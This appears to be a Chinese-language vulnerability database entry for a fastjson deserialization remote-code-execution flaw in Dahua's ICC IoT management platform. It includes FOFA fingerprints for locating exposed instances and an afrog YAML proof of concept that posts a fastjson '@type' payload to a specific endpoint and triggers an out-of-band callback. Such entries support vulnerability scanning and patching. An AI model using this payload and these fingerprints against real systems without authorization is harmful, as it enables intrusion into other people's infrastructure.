---
title: 'dahua-icc-sysusers-random-fastjson-rce: 大华ICC智能物联综合管理平台存在fastjson漏洞'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: 大华ICC智能物联综合管理平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-icc-sysusers-random-fastjson-rce.yaml
biupoc_url: https://poc.biu.life/ti/eg6z-tDwwmgJiuaD5KVHzz-EnLSFmW_baZFFZ-0bZZTBwwl6xtv2rtA_ICAzCGxuWxSNZQxFAFr_radaXdkUBMFcbPEIQkN3iJUE9zfcEeoSOIkM-vTLAvGC-0r_weebgPAOwnhgN1JIN_9izyjxqUf62GIpgtTGCqs
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8EICC%E6%99%BA%E8%83%BD%E7%89%A9%E8%81%94%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8fastjson%E6%BC%8F%E6%B4%9E.md
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/dahua/dahua-icc-fastjson-rce.yaml
- https://cn-sec.com/archives/2748897.html
- https://cn-sec.com/archives/2798382.html
- https://github.com/adysec/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8EICC%E6%99%BA%E8%83%BD%E7%89%A9%E8%81%94%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8fastjson%E6%BC%8F%E6%B4%9E.md
- https://nebula.wiki/%E6%BC%8F%E6%B4%9E%E5%BA%93/AC/%E5%A4%A7%E5%8D%8E
- https://blog.csdn.net/yxr520yj/article/details/144996039
- https://s4e.io/tools/dahua-icc-rce-scanner
- https://caidaome.com/?post=634
---

# dahua-icc-sysusers-random-fastjson-rce: 大华ICC智能物联综合管理平台存在fastjson漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eg6z-tDwwmgJiuaD5KVHzz-EnLSFmW_baZFFZ-0bZZTBwwl6xtv2rtA_ICAzCGxuWxSNZQxFAFr_radaXdkUBMFcbPEIQkN3iJUE9zfcEeoSOIkM-vTLAvGC-0r_weebgPAOwnhgN1JIN_9izyjxqUf62GIpgtTGCqs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：大华ICC智能物联综合管理平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

大华ICC智能物联综合管理平台是专门为大华股份研发的一款物联网管理平台，它可以对多个智能设备和系统进行统一管理和控制，方便用户实时了解和管理各个设备和系统的状态。该平台提供了一系列的智能化功能，包括设备管理、监控预警、数据分析等，旨在为用户提供更加智能、高效和便捷的物联网管理体验，其使用了alibaba fastjson，存在反序列化漏洞导致RCE。fofa: body="*客户端会小于800*" || icon_hash="-1935899595"

## PoC

```yaml
id: dahua-icc-sysusers-random-fastjson-rce

info:
  name: 大华ICC智能物联综合管理平台存在fastjson漏洞
  author: Co5mos
  severity: critical
  description: |-
    大华ICC智能物联综合管理平台是专门为大华股份研发的一款物联网管理平台，它可以对多个智能设备和系统进行统一管理和控制，方便用户实时了解和管理各个设备和系统的状态。该平台提供了一系列的智能化功能，包括设备管理、监控预警、数据分析等，旨在为用户提供更加智能、高效和便捷的物联网管理体验，其使用了alibaba fastjson，存在反序列化漏洞导致RCE。
    fofa: body="*客户端会小于800*" || icon_hash="-1935899595"
  tags: dahua,fastjson,rce
  created: 2025/08/07

set:
  oob: oob()
  oobHTTP: oob.HTTP
rules:
  r0:
    request:
      method: POST
      path: /evo-runs/v1.0/auths/sysusers/random
      headers:
        Content-Type: application/json
      body: |
        {
          "a":{
              "@type":"com.alibaba.fastjson.JSONObject",
              {"@type":"java.net.URL","val":"{{oobHTTP}}"}
          }""
        }
    expression: oobCheck(oob, oob.ProtocolHTTP, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_dahua-icc-sysusers-random-fastjson-rce-大华icc智能物联综合管理平台存在fastjson漏洞.yaml`](../../pocs/2025/2025_dahua-icc-sysusers-random-fastjson-rce-大华icc智能物联综合管理平台存在fastjson漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-icc-sysusers-random-fastjson-rce.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8EICC%E6%99%BA%E8%83%BD%E7%89%A9%E8%81%94%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8fastjson%E6%BC%8F%E6%B4%9E.md
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/dahua/dahua-icc-fastjson-rce.yaml
- https://cn-sec.com/archives/2748897.html
- https://cn-sec.com/archives/2798382.html
- https://github.com/adysec/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8EICC%E6%99%BA%E8%83%BD%E7%89%A9%E8%81%94%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8fastjson%E6%BC%8F%E6%B4%9E.md
- https://nebula.wiki/%E6%BC%8F%E6%B4%9E%E5%BA%93/AC/%E5%A4%A7%E5%8D%8E
- https://blog.csdn.net/yxr520yj/article/details/144996039
- https://s4e.io/tools/dahua-icc-rce-scanner
- https://caidaome.com/?post=634
